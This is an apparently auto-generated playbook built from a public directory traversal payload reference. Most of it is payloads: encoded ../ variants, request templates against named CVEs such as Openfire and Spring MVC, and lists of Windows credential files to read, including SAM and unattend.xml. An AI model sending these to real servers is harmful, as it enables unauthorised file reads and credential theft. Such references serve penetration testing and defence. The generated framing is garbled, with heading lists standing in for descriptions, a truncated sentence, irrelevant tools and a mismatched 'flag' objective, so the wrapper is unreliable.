# Directory Traversal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B44ACD80538910C2`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Directory Traversal/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Directory%20Traversal/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology URL Encoding Double URL Encoding Unicode Encoding Overlong UTF-8 Unicode Encoding Mangled Path NULL Bytes Reverse Proxy URL Implementation Exploit UNC Share ASPNET Cookieless IIS Short Name Java URL Protocol Path Traversal Linux Files Windows Files Labs References

## Concept

Tools Methodology URL Encoding Double URL Encoding Unicode Encoding Overlong UTF-8 Unicode Encoding Mangled Path NULL Bytes Reverse Proxy URL Implementation Exploit UNC Share ASPNET Cookieless IIS Short Name Java URL Protocol Path Traversal Linux Files Windows Files Labs References

## Objective

Reproduce the documented solution for Directory Traversal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Methodology
- URL Encoding
- Double URL Encoding
- Unicode Encoding

## Tools

strings, file

## Phases

### analysis: Methodology

We can use the .. characters to access the parent directory, the following strings are several encoding that can help you bypass a poorly implemented filter.

```bash
../
..\
..\/
%2e%2e%2f
%252e%252e%252f
%c0%ae%c0%ae%c0%af
%uff0e%uff0e%u2215
%uff0e%uff0e%u2216
```

### analysis: URL Encoding

Example: IPConfigure Orchid Core VMS 2.0.5 - Local File Inclusion

**Expected:** {{BaseURL}}/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e/etc/passwd

### analysis: Double URL Encoding

Double URL encoding is the process of applying URL encoding twice to a string. In URL encoding, special characters are replaced with a % followed by their hexadecimal ASCII value. Double encoding repeats this process on the already encoded string. Example: Spring MVC Directory Traversal Vulnerability (CVE-2018-1271)

**Expected:** {{BaseURL}}/static/%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini
{{BaseURL}}/spring-mvc-showcase/resources/%255c%255c..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/..%255c/windows/win.ini

### analysis: Unicode Encoding

Example: Openfire Administration Console - Authentication Bypass (CVE-2023-32315)

**Expected:** {{BaseURL}}/setup/setup-s/%u002e%u002e/%u002e%u002e/log.jsp

### analysis: Mangled Path

Sometimes you encounter a WAF which remove the ../ characters from the strings, just duplicate them. Example:: Mirasys DVMS Workstation <=5.12.6

```bash
..././
...\.\
```

**Expected:** {{BaseURL}}/.../.../.../.../.../.../.../.../.../windows/win.ini

### analysis: NULL Bytes

A null byte (%00), also known as a null character, is a special control character (0x00) in many programming languages and systems. It is often used as a string terminator in languages like C and C++. In directory traversal attacks, null bytes are used to manipulate or bypass server-side input validation mechanisms. Example: Homematic CCU3 CVE-2019-9726 Example: Kyocera Printer d-COPIA253MF CVE-2020-23575

**Expected:** {{BaseURL}}/.%00./.%00./etc/passwd
...
{{BaseURL}}/wlmeng/../../../../../../../../../../../etc/passwd%00index.htm

### analysis: Reverse Proxy URL Implementation

Nginx treats /..;/ as a directory while Tomcat treats it as it would treat /../ which allows us to access arbitrary servlets. Example: Pascom Cloud Phone System CVE-2021-45967 A configuration error between NGINX and a backend Tomcat server leads to a path traversal in the Tomcat server, exposing unintended endpoints.

```bash
..;/
```

**Expected:** {{BaseURL}}/services/pluginscript/..;/..;/..;/getFavicon?host={{interactsh-url}}

### analysis: UNC Share

A UNC (Universal Naming Convention) share is a standard format used to specify the location of resources, such as shared files, directories, or devices, on a network in a platform-independent manner. It is commonly used in Windows environments but is also supported by other operating systems. An attacker can inject a Windows UNC share (\\UNC\share\name) into a software system to potentially redirect access to an unintended location or arbitrary file. Also the machine might also authenticate on t

```bash
\\localhost\c$\windows\win.ini
```

### analysis: Java URL Protocol

Java's URL protocol when new URL('') is used allows the format url:URL

```bash
url:file:///etc/passwd
url:http://127.0.0.1:8080
```

### analysis: Windows Files

The files license.rtf and win.ini are consistently present on modern Windows systems, making them a reliable target for testing path traversal vulnerabilities. While their content isn't particularly sensitive or interesting, they serves well as a proof of concept. A list of files / paths to probe when arbitrary files can be read on a Microsoft Windows operating system: soffensive/windowsblindread

```bash
C:\Windows\win.ini
C:\windows\system32\license.rtf
```

### analysis: Windows Files (command 2)

The files license.rtf and win.ini are consistently present on modern Windows systems, making them a reliable target for testing path traversal vulnerabilities. While their content isn't particularly sensitive or interesting, they serves well as a proof of concept. A list of files / paths to probe when arbitrary files can be read on a Microsoft Windows operating system: soffensive/windowsblindread

```bash
c:/inetpub/logs/logfiles
c:/inetpub/wwwroot/global.asa
c:/inetpub/wwwroot/index.asp
c:/inetpub/wwwroot/web.config
c:/sysprep.inf
c:/sysprep.xml
c:/sysprep/sysprep.inf
c:/sysprep/sysprep.xml
c:/system32/inetsrv/metabase.xml
c:/sysprep.inf
c:/sysprep.xml
c:/sysprep/sysprep.inf
c:/sysprep/sysprep.xml
c:/system volume information/wpsettings.dat
c:/system32/inetsrv/metabase.xml
c:/unattend.txt
c:/unattend.xml
c:/unattended.txt
c:/unattended.xml
c:/windows/repair/sam
c:/windows/repair/system
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Directory Traversal/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Directory%20Traversal/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
